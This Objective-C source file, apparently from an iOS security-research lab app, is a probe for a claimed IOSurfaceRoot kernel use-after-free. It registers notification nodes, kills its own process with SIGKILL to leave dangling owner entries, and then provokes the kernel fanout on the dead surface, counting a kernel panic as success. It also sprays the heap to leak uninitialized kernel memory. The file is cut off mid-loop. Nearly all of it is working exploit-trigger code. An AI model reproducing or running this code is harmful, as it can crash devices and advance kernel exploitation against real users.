//
//  P199DanglingOwner.m — the UC-destructor dangling-owner probe (note 296 §101).
//
//  RE FINDING (out/rc/IOSURFACE_SECOND_BUG_24C65.md): the 112477 fix is
//  sound for clean closes, BUT the UC destructor (0xfffffe000a3d1a48)
//  frees the clients array with NO remove_by_owner sweep — the sweep
//  lives ONLY in clientClose, gated on the +0xf0 open-flag. A user
//  client that dies WITHOUT a clean clientClose (the SIGKILL /
//  task-teardown path) leaves DANGLING-OWNER nodes in the ROOT-level
//  notify registry (root+0x188/+0x190). The fanout walker then does an
//  UNGUARDED lock+read+SEND on freed memory (_sendAsyncResult64, port
//  from node+0x10 — RAW kernel port pointer, NO PAC; body carries five
//  never-initialized heap words = in-flight kernel heap disclosure).
//
//  THIS PROBE (three stages, one per launch):
//    A (always, clean): open conn, register ONE node (sel-17 async
//        contract, p168's proven ABI), release the surface to fire the
//        unused-transition fanout, DRAIN the wake port — a received
//        notification = the clean-path fanout receipt (first direct
//        observation of the notification machinery). Then dereg (sel-18)
//        and close CLEANLY — no state left behind.
//    B (ARM-GATED, p199_arm.txt): register 8 nodes with distinct dup
//        keys, write the dangling-marker file, then kill(getpid(),SIGKILL)
//        — the UNCLEAN death. The destructor path skips the sweep =>
//        dangling-owner nodes persist in the root registry.
//    C (auto when the marker file exists): fresh instance detects the
//        dangling marker and runs a bounded surface churn to fire the
//        fanout onto the dead owner's nodes. KERNEL PANIC = THE RECEIPT
//        (.ips FIRST, pull before anything). Survival = honest negative;
//        the freed memory may still be coherent — re-tap re-rolls.
//
//  Stage A is clean-by-construction (dereg on exit). Stage B is
//  deliberately destructive and ARM-GATED. One tap per force-quit.
//  SELF-ARMING for A/C: kill switch p199_noarm.txt reverts to the
//  manual arm law. hasKread stays NO (kread32 gate).
//

#import "P199DanglingOwner.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"
#import "P007Board.h"

#import <Foundation/Foundation.h>
#import <CoreFoundation/CoreFoundation.h>
#import <mach/mach.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <signal.h>
#import <unistd.h>

typedef mach_port_t io_obj_t;
typedef CFMutableDictionaryRef (*p199_match_t)(const void *);
typedef io_obj_t (*p199_getsvc_t)(mach_port_t, CFDictionaryRef);
typedef kern_return_t (*p199_open_t)(io_obj_t, mach_port_t, uint32_t, io_obj_t *);
typedef kern_return_t (*p199_close_t)(io_obj_t);
typedef kern_return_t (*p199_struct_t)(io_obj_t, uint32_t,
                                       const void *, uint32_t,
                                       const void *, uint32_t,
                                       void *, uint32_t *,
                                       void *, uint32_t *);
typedef kern_return_t (*p199_acall_t)(io_obj_t, uint32_t, mach_port_t,
                                     uint64_t *, uint32_t,
                                     const uint64_t *, uint32_t,
                                     const void *, uint32_t,
                                     void *, uint32_t *,
                                     void *, uint32_t *);
/* v5: sync scalar/struct method (IOConnectCallMethod) — the sel-4 attach
   and the sel-15 decrement are SCALAR calls (RE: IOSURFACE_UC_SELECTOR_
   TABLE_24C65.md Q2/Q3). */
typedef kern_return_t (*p199_method_t)(io_obj_t, uint32_t,
                                       const uint64_t *, uint32_t,
                                       const void *, size_t,
                                       uint64_t *, uint32_t *,
                                       void *, size_t *);
typedef CFTypeRef (*p199_create_t)(CFDictionaryRef);
typedef uint32_t (*p199_getid_t)(CFTypeRef);
typedef void (*p199_rel_t)(CFTypeRef);
/* v4: the fanout trigger (RE T2) is the surface USE-COUNT 0->1->0
   "became unused" transition (0xfffffe000a3ba3fc), NOT the object
   release — v3 released + drained 1.5s and nothing fired because
   nothing ever incremented the use count. */
typedef void (*p199_ucv_t)(CFTypeRef);
typedef int  (*p199_ucg_t)(CFTypeRef);
/* v10: our own surface's userland mapping — the cross-process discriminator
   (the PiP observation): the client-info VAs compared against the base
   THE KERNEL MAPPED FOR US. OWN => self-record, layout churn. A qword that
   matches neither base / repeats across attaches => foreign or global. */
typedef void *(*p199_base_t)(CFTypeRef);

#define P199_BUILD      @"p199-dangling-owner-v11-targeted"
#define P199_N_DANGLE   8
#define P199_CHURN      64

static p199_match_t   sMatch;
static p199_getsvc_t  sGetSvc;
static p199_open_t    sOpen;
static p199_close_t   sClose;
static p199_struct_t  sStruct;
static p199_acall_t   sACall;
static p199_create_t  sCreate;
static p199_getid_t   sGetID;
static p199_rel_t     sRel;
static p199_ucv_t     sInc, sDec;
static p199_ucg_t     sGetUse;
static p199_method_t  sMethod;
static p199_base_t    sGetBase;

static const char *p199_root = "IOSurfaceRoot";
typedef struct { uint64_t a, b, c; } p199_in24_t;

static int g_fd = -1;
static void L(NSString *s) {
    const char *c = s.UTF8String;
    if (g_fd >= 0 && c) { write(g_fd, c, strlen(c)); write(g_fd, "\n", 1); fcntl(g_fd, F_FULLFSYNC); }
}
static NSString *docsPath(void) {
    return [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject ?: @"" copy];
}
static mach_port_t p199_wake(void) {
    mach_port_t p = MACH_PORT_NULL;
    if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p) != KERN_SUCCESS)
        return MACH_PORT_NULL;
    return p;
}
/* the p168-proven shape-1 async contract (the ONLY shape that registers).
   v2 fix: the wake port needs a SEND right inserted before the async call
   (the MIG message embeds the port; a bare receive right can't travel).
   Also added: the 4-shape calibration sweep from p168 — the 2c2-vs-2c9-
   vs-2e2-vs-0 decode tells us exactly which gate rejects the call. */
static kern_return_t p199_regshape(io_obj_t c, uint32_t sel, const p199_in24_t *in,
                                   int shape, mach_port_t wp, BOOL withSend) {
    p199_in24_t buf = in ? *in : (p199_in24_t){0,0,0};
    uint64_t ref = 0x1122334455667788ull, zero = 0;
    uint32_t soc = 0;
    if (withSend && wp)
        mach_port_insert_right(mach_task_self(), wp, wp, MACH_MSG_TYPE_MAKE_SEND);
    switch (shape) {
        case 0:  return sStruct ? sStruct(c, sel, &buf, sizeof(buf), NULL, 0, NULL, NULL, NULL, NULL)
                                : (kern_return_t)0xe00002c2;
        case 1:  return sACall(c, sel, wp, &ref, 1, NULL, 0, &buf, sizeof(buf), NULL, &soc, NULL, 0);
        case 2:  return sACall(c, sel, wp, &zero, 1, NULL, 0, &buf, sizeof(buf), NULL, &soc, NULL, 0);
        case 3:  return sACall(c, sel, wp, &ref, 1, NULL, 0, &buf, sizeof(buf), NULL, NULL, NULL, 0);
        default: return sACall(c, sel, wp, NULL, 0, NULL, 0, &buf, sizeof(buf), NULL, &soc, NULL, 0);
    }
}
static kern_return_t p199_reg(io_obj_t c, uint32_t sel, const p199_in24_t *in, mach_port_t wp) {
    return p199_regshape(c, sel, in, 1, wp, YES);   /* v2: with send right */
}
/* v5.1: the RE-VERIFIED message layout (IOSURFACE_UC_SELECTOR_TABLE_24C65.md,
   INDEPENDENT VERIFICATION section): msgh_id 0x35, msgh_bits 0x13; the
   64-bit record path copies 7 raw qwords to msg+0x30..0x68 ({in0, key,
   G1..G5, in2}), a 32-bit result word at msg+0x68, then {key, surface_id}
   at msg+0x6c. The FIVE never-initialized words G1..G5 sit raw at
   msg+0x40..0x68 = body[0x28..0x50] — the uninit-words heap oracle.
   msgh_size (0x80 vs 0x54) discriminates the 64/32-bit layouts. */
typedef struct {
    uint32_t msgh_id, msgh_size;
    int band; uint64_t firstBand;
    uint64_t g[5];      /* G1..G5 — never initialized by the register path */
    uint64_t echo[2];   /* {key, surface_id} from the fanout args */
    int haveEcho;
} p199_msg_t;
static BOOL p199_drain(mach_port_t wp, p199_msg_t *out) {
    struct { mach_msg_header_t h; uint8_t body[256]; } msg;
    memset(&msg, 0, sizeof msg);
    memset(out, 0, sizeof *out);
    msg.h.msgh_local_port = wp;
    msg.h.msgh_size = sizeof msg;
    kern_return_t kr = mach_msg(&msg.h, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0, sizeof msg,
                                wp, 300, MACH_PORT_NULL);
    if (kr != KERN_SUCCESS) return NO;
    out->msgh_id = msg.h.msgh_id;
    out->msgh_size = msg.h.msgh_size;
    const uint64_t *qs = (const uint64_t *)msg.body;
    for (size_t i = 0; i < sizeof msg.body / 8; i++) {
        uint64_t q = qs[i], hi = q >> 32;
        if (hi == 0xfffffe00 || (hi >= 0xffffffe0 && hi <= 0xffffffee) || (q >> 36) == 0xfffffff) {
            if (!out->band) out->firstBand = q;
            out->band++;
        }
    }
    for (int i = 0; i < 5; i++) out->g[i] = qs[(0x28 + i * 8) / 8];   /* msg+0x40..0x68 */
    if (out->msgh_size >= 0x64) {
        out->echo[0] = qs[0x54 / 8];                                   /* msg+0x6c: key */
        out->echo[1] = qs[0x5c / 8];                                   /* msg+0x74: sid */
        out->haveEcho = 1;
    }
    return YES;
}
static CFTypeRef p199_mk_surf_wh(int32_t w, int32_t h) {
    CFMutableDictionaryRef p = CFDictionaryCreateMutable(
        kCFAllocatorDefault, 2, &kCFTypeDictionaryKeyCallBacks,
        &kCFTypeDictionaryValueCallBacks);
    CFNumberRef nw = CFNumberCreate(NULL, kCFNumberSInt32Type, &w);
    CFNumberRef nh = CFNumberCreate(NULL, kCFNumberSInt32Type, &h);
    CFDictionarySetValue(p, CFSTR("IOSurfaceWidth"), nw);
    CFDictionarySetValue(p, CFSTR("IOSurfaceHeight"), nh);
    CFRelease(nw); CFRelease(nh);
    CFTypeRef s = sCreate ? sCreate(p) : NULL;
    CFRelease(p);
    return s;
}
static CFTypeRef p199_mk_surf(void) { return p199_mk_surf_wh(64, 64); }

@implementation P199DanglingOwner

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = docsPath();
    int lfd = open([docs stringByAppendingPathComponent:@"p199_dangling_log.txt"].fileSystemRepresentation,
                   O_CREAT | O_WRONLY | O_TRUNC, 0644);
    g_fd = lfd;
    void (^O)(NSString *) = ^(NSString *s) { [log appendString:s]; [log appendString:@"\n"]; L(s); };

    O([NSString stringWithFormat:@"=== p199 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P199_BUILD]);
    O([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    O(@"DANGLING-OWNER PROBE v10 (Documents/p199_mode.txt = spray|twosurf|solo1|solo0; default = the "
      @"v9 recipe): A=clean fanout receipt via the RE-proven recipe — sel-4 ATTACH {sid} "
      @"(populates our connection's clients[] — the notifyOne validation), sel-17 async register, "
      @"sel-15 DECREMENT {sid,0} (the only fanout call site in the kext), wake-port drain + message-body "
      @"band scan (the uninit-record-words oracle). B (ARM-GATED p199_arm.txt)=register 8 nodes then "
      @"SIGKILL self — the unclean death that skips the registry sweep. C (auto)=detect prior dangling "
      @"marker + provoke the fanout (attach+decrement churn). KERNEL PANIC = RECEIPT (.ips FIRST). "
      @"One tap per force-quit. hasKread stays NO.");

    NSFileManager *fm = [NSFileManager defaultManager];
    if ([fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p199_noarm.txt"]] &&
        ![fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p199_arm.txt"]]) {
        O(@"[arm] kill switch present, no arm file — MANUAL ARM LAW: create Documents/p199_arm.txt and re-tap.");
        if (lfd >= 0) close(lfd);
        return log;
    }
    BOOL arm = [fm fileExistsAtPath:[docs stringByAppendingPathComponent:@"p199_arm.txt"]];
    O([NSString stringWithFormat:@"[arm] %@ (stage B will %@)", arm ? @"ARMED" : @"SAFE",
       arm ? @"register + SIGKILL self" : @"clean stage A only"]);
    /* v10 mode selection: Documents/p199_mode.txt picks the stage-A variant
       per tap WITHOUT rebuilds (the arm-file law pattern).
         "spray"   = pre-dirty the record zone, then the v9 recipe (the
                     band=0 x16 DETERMINISM means the oracle needs recycle).
         "twosurf" = attach TWO surfaces and compare each client-info
                     against that surface's KNOWN mapped base — the
                     cross-process discriminator for the PiP observation.
         "solo1"/"solo0" = transition-attribution (one direction only). */
    NSString *mode = [NSString stringWithContentsOfFile:
                        [docs stringByAppendingPathComponent:@"p199_mode.txt"]
                    encoding:NSUTF8StringEncoding error:nil] ?: @"";
    mode = [mode stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
    O([NSString stringWithFormat:@"[mode] %@ (spray|twosurf|solo1|solo0; default = the v9 recipe)",
       mode.length ? mode : @"(none — v9 recipe)"]);

    void *iokit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY);
    sMatch  = (p199_match_t)dlsym(iokit, "IOServiceMatching");
    sGetSvc = (p199_getsvc_t)dlsym(iokit, "IOServiceGetMatchingService");
    sOpen   = (p199_open_t)dlsym(iokit, "IOServiceOpen");
    sClose  = (p199_close_t)dlsym(iokit, "IOServiceClose");
    sStruct = (p199_struct_t)dlsym(iokit, "IOConnectCallStructMethod");
    sACall  = (p199_acall_t)dlsym(iokit, "IOConnectCallAsyncMethod");
    sCreate = (p199_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    sGetID  = (p199_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    sRel    = (p199_rel_t)dlsym(RTLD_DEFAULT, "CFRelease");
    sInc    = (p199_ucv_t)dlsym(RTLD_DEFAULT, "IOSurfaceIncrementUseCount");
    sDec    = (p199_ucv_t)dlsym(RTLD_DEFAULT, "IOSurfaceDecrementUseCount");
    sGetUse = (p199_ucg_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetUseCount");
    sMethod = (p199_method_t)dlsym(iokit, "IOConnectCallMethod");
    sGetBase = (p199_base_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    O([NSString stringWithFormat:@"dlsym: match=%d svc=%d open=%d close=%d async=%d create=%d getid=%d "
                                @"usecount(inc=%d dec=%d get=%d) method=%d base=%d",
        sMatch != NULL, sGetSvc != NULL, sOpen != NULL, sClose != NULL, sACall != NULL,
        sCreate != NULL, sGetID != NULL, sInc != NULL, sDec != NULL, sGetUse != NULL,
        sMethod != NULL, sGetBase != NULL]);
    if (!sMatch || !sGetSvc || !sOpen || !sACall || !sCreate || !sGetID || !sRel) {
        O(@"STOP: symbol resolution failed");
        if (lfd >= 0) close(lfd);
        return log;
    }

    /* ---------- Stage C first: did a previous unclean death dangle nodes? ---------- */
    NSString *dmark = [docs stringByAppendingPathComponent:@"p199_dangling.txt"];
    if ([fm fileExistsAtPath:dmark]) {
        O(@"*** STAGE C: DANGLING NODES from a prior unclean death are present (p199_dangling.txt) — "
          @"provoking the fanout NOW. KERNEL PANIC = the receipt (.ips first). ***");
        io_obj_t svc = sGetSvc(0, sMatch(p199_root));
        io_obj_t conn = 0;
        if (svc && sOpen(svc, mach_task_self(), 0, &conn) == KERN_SUCCESS && conn) {
            /* v11: THE TARGETED PROVOCATION. The receipts (16/16) + the
               v7 decode say notifyOne validates the TRIGGERED surface's
               clients[] and walks ITS nodes — a fresh sid's fanout may
               never enter the DEAD owner's nodes (they belong to the DEAD
               session's sid). The marker now carries that sid (v11 stage B
               writes it): attach + BOTH halves' decrements ON THE DEAD SID
               = the walk that actually touches the dangling nodes. */
            uint32_t dsid = 0;
            NSString *msid = ([NSString stringWithContentsOfFile:dmark
                                        encoding:NSUTF8StringEncoding error:nil] ?: @"");
            msid = [msid stringByTrimmingCharactersInSet:[NSCharacterSet whitespaceAndNewlineCharacterSet]];
            if (msid.length) dsid = (uint32_t)[msid intValue];
            if (dsid && sMethod) {
                uint64_t a1[1] = { dsid };
                uint8_t ab[0x100]; size_t abn = sizeof ab;
                uint32_t an = 0;
                kern_return_t k4t = sMethod(conn, 4, a1, 1, NULL, 0, NULL, &an, ab, &abn);
                O([NSString stringWithFormat:@"  stage C TARGETED: dead sid=%u (from the marker) — attach -> "
                                       @"kr=%#x; firing BOTH halves' decrements on THAT surface (its "
                                       @"clients[] holds the dangling owner's nodes — the walk the "
                                       @"fresh-sid churn cannot reach)", dsid, (unsigned)k4t]);
                int tf = 0;
                for (int r = 0; r < 10 && tf < 20; r++) {
                    uint64_t d0[2] = { dsid, 0 }, d1[2] = { dsid, 1 };
                    uint32_t dn = 0;
                    sMethod(conn, 15, d0, 2, NULL, 0, NULL, &dn, NULL, NULL);
                    sMethod(conn, 15, d1, 2, NULL, 0, NULL, &dn, NULL, NULL);
                    tf += 2;
                    usleep(30000);
                }
                O([NSString stringWithFormat:@"  stage C targeted done: %d decrements on the dead sid. "
                                       @"KERNEL PANIC = THE RECEIPT (.ips first). Survived => the freed "
                                       @"owner rejected or coherent; re-tap re-rolls.", tf]);
            } else {
                O(@"  stage C: marker carries no sid (a pre-v11 death) — fresh-sid churn only");
            }
            int fired = 0;
            for (int i = 0; i < P199_CHURN; i++) {
                CFTypeRef s = p199_mk_surf();
                if (!s) continue;
                uint32_t sid = sGetID(s);
                /* v5: the DETERMINISTIC provocation (RE Q3) — per fresh
                   surface: sel-4 attach then sel-15 {sid, 0}. The decrement
                   walks the root and fires the fanout (the only call site
                   in the kext) onto ALL nodes incl. any dangling-owner
                   ones. The v4 release/inc-dec churn never fired anything. */
                if (sMethod) {
                    uint64_t a1[1] = { sid }; uint32_t an = 0;
                    uint8_t ab[64] = {0}; size_t abn = sizeof ab;
                    sMethod(conn, 4, a1, 1, NULL, 0, NULL, &an, ab, &abn);
                    uint64_t d15[2] = { sid, 0 }; uint32_t dn = 0;
                    sMethod(conn, 15, d15, 2, NULL, 0, NULL, &dn, NULL, NULL);
                }
                sRel(s);
                fired++;
                usleep(20000);
            }
            O([NSString stringWithFormat:@"  stage C churn: %d attach+decrement cycles fired (each fires "
                                      @"the fanout onto any dangling-owner nodes). Survived this tap => "
                                      @"freed owner memory still coherent; re-tap re-rolls. Any kernel "
                                      @"panic = receipt (pull .ips BEFORE rebooting).", fired]);
            [[P007Board shared] recordReceipt:@"fanout_provocation"
                                      detail:@"stage C churn with use-count transitions onto prior dangling nodes"
                                     artifact:@"p199_dangling_log.txt"
                                      source:@"p199"];
            sClose(conn);
            O(@"[state] stage C ran this tap — if the stage-A registers ALL 2c2 below, the register gate "
              @"is PROCESS-GLOBAL for this tap (the 16 receipt-taps had NO stage C and registered fine). "
              @"Also label the PiP ON/OFF state in the runbook — two v10 taps with all-2c2 registers "
              @"coincided with media-pipeline activity.");
        } else {
            O(@"  stage C: could not open conn (churn skipped)");
        }
    }

    /* ---------- Stage A: clean fanout receipt ---------- */
    io_obj_t svc = sGetSvc(0, sMatch(p199_root));
    io_obj_t conn = 0;
    kern_return_t kr = svc ? sOpen(svc, mach_task_self(), 0, &conn) : 0xe00002eb;
    O([NSString stringWithFormat:@"[open] svc=%#x kr=%#x conn=%#x",
       (unsigned)(uintptr_t)svc, (unsigned)kr, (unsigned)conn]);
    if (kr != KERN_SUCCESS || !conn) { O(@"[-] no IOSurfaceRoot UC"); if (lfd >= 0) close(lfd); return log; }

    CFTypeRef s = p199_mk_surf();
    uint32_t sid = s ? sGetID(s) : 0;
    O([NSString stringWithFormat:@"[surf] %@ sid=%u", s ? @"ok" : @"fail", sid]);
    void *ownBase = (s && sGetBase) ? sGetBase(s) : NULL;
    if (s) O([NSString stringWithFormat:@"[own-VA] our surface's mapped backing base: %p — the client-info "
                                    @"VAs are compared against this (OWN vs FOREIGN)", ownBase]);
    /* v7: ISOLATION + THE REORDERED RECIPE. The v6 tap decoded: sel-4 attach
       SUCCEEDS with the full 0xc68 out struct (client-info carries the
       recorded userland VA + surface geometry — the attach is PROVEN), but
       every subsequent async register 2c2'd — while the same sweep worked
       in v5b AFTER A FAILED attach. The poison is therefore the SUCCESSFUL
       attach or the sel-13 call. THE RECIPE FIX: notifyOne validates
       owner->clients[sid] at FANOUT time, not register time — REGISTER
       FIRST, ATTACH SECOND, DECREMENT THIRD is equivalent and sidesteps
       whatever the attach poisons. This tap runs the isolation ladder
       (baseline sweep -> sel-13 -> register -> attach -> register) AND the
       receipt attempt with the pre-registered nodes. */
    mach_port_t wp = p199_wake();
    void (^stats13)(const char *) = ^(const char *tag) {
        uint8_t st[0x28];
        memset(st, 0, sizeof st);
        size_t stN = sizeof st;
        uint32_t sN = 0;
        kern_return_t k13 = sMethod ? sMethod(conn, 13, NULL, 0, NULL, 0, NULL, &sN, st, &stN)
                                    : (kern_return_t)0xe00002c7;
        NSMutableString *hx = [NSMutableString string];
        for (size_t i = 0; i < stN && i < 0x28; i++) [hx appendFormat:@"%02x", st[i]];
        O([NSString stringWithFormat:@"[A] sel-13 stats (%s) -> kr=%#x (%zu bytes: %@)",
           tag, (unsigned)k13, stN, hx.length ? hx : @"(none)"]);
    };
    /* A1: BASELINE sweep — register BEFORE sel-13/attach (the v3/v5b order
       that worked). If THIS fails, the poison predates our calls. */
    O(@"[A1] BASELINE sweep (register first — the v5b-known-good order):");
    BOOL anyRegistered = NO;
    for (int shape = 0; shape < 4; shape++) {
        p199_in24_t rs = { sid, (uint64_t)(0x1990 + shape), sid };
        kern_return_t r = p199_regshape(conn, 17, &rs, shape, wp, YES);
        O([NSString stringWithFormat:@"      shape=%d (key 0x%llx) -> kr=%#x", shape,
           (unsigned long long)(0x1990 + shape), (unsigned)r]);
        if (r == KERN_SUCCESS) anyRegistered = YES;
    }
    /* A2: sel-13 stats (v6 called it before the failing sweep — isolate it) */
    stats13("pre-attach");
    /* A3: register AFTER sel-13 — does sel-13 poison the async path? */
    {
        p199_in24_t r3 = { sid, 0x1995, sid };
        kern_return_t r = p199_regshape(conn, 17, &r3, 1, wp, YES);
        O([NSString stringWithFormat:@"[A3] register after sel-13 (key 0x1995) -> kr=%#x %@", (unsigned)r,
           r == KERN_SUCCESS ? @"— sel-13 is NOT the poison" : @"— sel-13 may be the poison"]);
        if (r == KERN_SUCCESS) anyRegistered = YES;
    }
    /* A4: THE ATTACH at the PROVEN size (0xc68 — skip the 0x58 probe) */
    uint64_t cin[1] = { sid };
    uint8_t cinfo[0xc68];
    memset(cinfo, 0, sizeof cinfo);
    size_t cinfoN = sizeof cinfo;
    uint32_t coutN = 0;
    kern_return_t kr4 = sMethod ? sMethod(conn, 4, cin, 1, NULL, 0, NULL, &coutN, cinfo, &cinfoN)
                                : (kern_return_t)0xe00002c7;
    O([NSString stringWithFormat:@"[A4] sel-4 attach {sid=%u} outsize 0xc68 -> kr=%#x", sid, (unsigned)kr4]);
    if (kr4 == KERN_SUCCESS) {
        NSMutableString *hex = [NSMutableString string];
        for (size_t i = 0; i < cinfoN && i < 0x40; i++) [hex appendFormat:@"%02x", cinfo[i]];
        O([NSString stringWithFormat:@"[A4] ATTACHED (client-info %zu bytes, first 0x40: %@)", cinfoN,
           hex.length ? hex : @"(none)"]);
        /* v10: the client-info decode — [q0][q1][q2][q3=sid][geom tail].
           Verdicts vs OUR mapped base (the PiP question): OWN(BASE) |
           OWN(NEAR) | FOREIGN-CAND. The q1/q2 separation is the observed
           A/B signal (80KB solo vs 1.29MB with PiP = the plane-pair
           signature). */
        if (cinfoN >= 0x20) {
            uint64_t q0, q1, q2, q3;
            memcpy(&q0, cinfo, 8);
            memcpy(&q1, cinfo + 8, 8);
            memcpy(&q2, cinfo + 16, 8);
            memcpy(&q3, cinfo + 24, 8);
            uint64_t b0 = (uint64_t)(uintptr_t)ownBase;
            uint64_t d0 = (q0 > b0) ? (q0 - b0) : (b0 - q0);
            const char *v0 = !b0 ? "N/A(no-own-base)"
                             : (q0 == b0) ? "OWN(BASE)"
                             : (d0 < 0x200000) ? "OWN(NEAR)" : "FOREIGN-CAND";
            O([NSString stringWithFormat:@"[clientinfo] q0=%#llx (%@) q1=%#llx q2=%#llx (q1/q2 separation "
                                        @"=%lld bytes) q3=%llu (sid) — the PiP A/B question: this tap's "
                                        @"state is '%@'; run the same mode with PiP ON to compare",
               (unsigned long long)q0, [NSString stringWithUTF8String:v0],
               (unsigned long long)q1, (unsigned long long)q2,
               (long long)(q1 > q2 ? (long long)(q1 - q2) : -(long long)(q2 - q1)),
               (unsigned long long)q3,
               [mode isEqualToString:@"twosurf"] ? @"twosurf" : (mode.length ? mode : @"default")]);
        }
    } else {
        O(@"[A4] attach refused — decode: already-attached or root-lookup (the shared err+5 path)");
    }
    /* v10 twosurf: the CROSS-PROCESS DISCRIMINATOR (the PiP observation).
       Attach a SECOND surface and compare each client-info against that
       surface's OWN mapped base: q0==own-BASE => the kernel records OUR
       mapping (self-record; PiP merely churns the layout). A qword that is
       IDENTICAL across both attaches, or matches NEITHER base => a global/
       foreign pointer in the record = the cross-process capture candidate
       (the p198-class question). */
    if ([mode isEqualToString:@"twosurf"] && s && sCreate && sRel && sGetBase && sMethod && kr4 == KERN_SUCCESS) {
        CFTypeRef s2 = p199_mk_surf_wh(192, 192);
        if (s2) {
            uint32_t sid2 = sGetID(s2);
            void *base2 = sGetBase(s2);
            O([NSString stringWithFormat:@"[twosurf] B sid=%u own-base=%p", sid2, base2]);
            uint64_t cin2[1] = { sid2 };
            uint8_t cinfo2[0xc68];
            memset(cinfo2, 0, sizeof cinfo2);
            size_t n2 = sizeof cinfo2;
            uint32_t o2 = 0;
            kern_return_t k42 = sMethod(conn, 4, cin2, 1, NULL, 0, NULL, &o2, cinfo2, &n2);
            O([NSString stringWithFormat:@"[twosurf] sel-4 attach {sid=%u} -> kr=%#x (%zu bytes)",
               sid2, (unsigned)k42, n2]);
            if (k42 == KERN_SUCCESS && n2 >= 0x20) {
                uint64_t qA[4], qB[4];
                memcpy(qA, cinfo, 32);
                memcpy(qB, cinfo2, 32);
                for (int i = 0; i < 3; i++) {
                    const char *ver;
                    if (qA[i] == qB[i]) ver = "A==B — GLOBAL/foreign candidate";
                    else if (ownBase && qA[i] == (uint64_t)(uintptr_t)ownBase) ver = "A=own-base(A)";
                    else if (base2 && qB[i] == (uint64_t)(uintptr_t)base2) ver = "B=own-base(B)";
                    else ver = "per-attach VAs (differs)";
                    O([NSString stringWithFormat:@"[twosurf] q%d: A=%#llx B=%#llx — %@",
                       i, (unsigned long long)qA[i], (unsigned long long)qB[i],
                       [NSString stringWithUTF8String:ver]]);
                }
                O(@"[twosurf] verdict: any A==B equality = GLOBAL/foreign capture candidate; "
                  @"q0=each-own-base = SELF-record (PiP churns layout only). Run piP ON for the A/B.");
            }
            sRel(s2);
        }
    }
    stats13("post-attach");
    /* A5: register AFTER the attach — the v6 failing case, isolated */
    {
        p199_in24_t r5 = { sid, 0x1997, sid };
        kern_return_t r = p199_regshape(conn, 17, &r5, 1, wp, YES);
        O([NSString stringWithFormat:@"[A5] register after attach (key 0x1997) -> kr=%#x %@", (unsigned)r,
           r == KERN_SUCCESS ? @"— the attach is NOT the poison" : @"— THE ATTACH POISONS the async register (v6 decode confirmed)"]);
        if (r == KERN_SUCCESS) anyRegistered = YES;
    }
    if (anyRegistered && s) {
        /* v9: THE PURGEABLE-ARM + DIRECTION SWEEP. The v8 tap: sel-15 {sid,0}
           x6 all kr=0, NO became-unused — the pin-count theory is refuted (or
           scalar1=0 is the INCREMENT half). The RE's two undecoded pieces:
           (a) scalar1 picks the CAS half (direction) — {sid,1} untried;
           (b) sel-14 is the purgeable-state sibling ("Purgeable family
           INFERRED") and the trigger walk checks purge-inhibit at
           surface+0x3d2 — a normally-created surface is NONVOLATILE and may
           need the purgeable arm before became-unused can fire. v9: arm with
           sel-14 in both states, then interleave sel-15 directions. */
        if (sGetUse) O([NSString stringWithFormat:@"[A] framework use-count (informational): %d", sGetUse(s)]);
        uint64_t s14[2] = { sid, 0 };
        uint32_t s14N = 0;
        kern_return_t k14a = sMethod ? sMethod(conn, 14, s14, 2, NULL, 0, NULL, &s14N, NULL, NULL)
                                     : (kern_return_t)0xe00002c7;
        O([NSString stringWithFormat:@"[A] sel-14 {sid=%u, 0} (purgeable arm A) -> kr=%#x", sid, (unsigned)k14a]);
        uint64_t s14b[2] = { sid, 1 };
        kern_return_t k14b = sMethod ? sMethod(conn, 14, s14b, 2, NULL, 0, NULL, &s14N, NULL, NULL)
                                     : (kern_return_t)0xe00002c7;
        O([NSString stringWithFormat:@"[A] sel-14 {sid=%u, 1} (purgeable arm B) -> kr=%#x", sid, (unsigned)k14b]);
        /* v10 spray-mode: dirty the record zone RIGHT before the trigger.
           16/16 v9 receipts came back band=0 (fresh-page determinism) —
           the uninit-words oracle needs the fanout record allocation to
           RECYCLE dirty memory: free-then-realloc churn of similar-size
           kernel allocations (ports + surfaces), no attach/dec churn. */
        if ([mode isEqualToString:@"spray"] && sCreate && sRel) {
            O(@"[SPRAY] pre-dirtying the record zone: 16 port alloc/free + 12 surface create/release "
              @"(sizes 64/128/256), then the trigger — band>0 = THE ORACLE DELIVERED");
            for (int i = 0; i < 16; i++) {
                mach_port_t p2 = MACH_PORT_NULL;
                if (mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &p2) == KERN_SUCCESS)
                    mach_port_mod_refs(mach_task_self(), p2, MACH_PORT_RIGHT_RECEIVE, -1);
            }
            static const int szc[3] = { 64, 128, 256 };
            for (int i = 0; i < 12; i++) {
                CFTypeRef sw = p199_mk_surf_wh(szc[i % 3], szc[i % 3]);
                if (sw) sRel(sw);
            }
        }
        p199_msg_t m = {0};
        int got = 0;
        if ([mode isEqualToString:@"solo1"] || [mode isEqualToString:@"solo0"]) {
            /* v10 attribution: ONE direction only. Receipt in solo1 => the
               UPPER half ({sid,1}) is the trigger (the dual-half CAS law),
               PROVEN; receipt in solo0 => the lower half. No receipt =>
               the OTHER direction carries the transition (or arms matter). */
            int d = [mode isEqualToString:@"solo1"] ? 1 : 0;
            O([NSString stringWithFormat:@"[SOLO] direction=%d only — a receipt here attributes the "
                                    @"1->0 transition (16 taps can't: both directions ran before each)", d]);
            for (int round = 0; round < 6 && !got; round++) {
                uint64_t decx[2] = { sid, (uint64_t)d };
                uint32_t dN = 0;
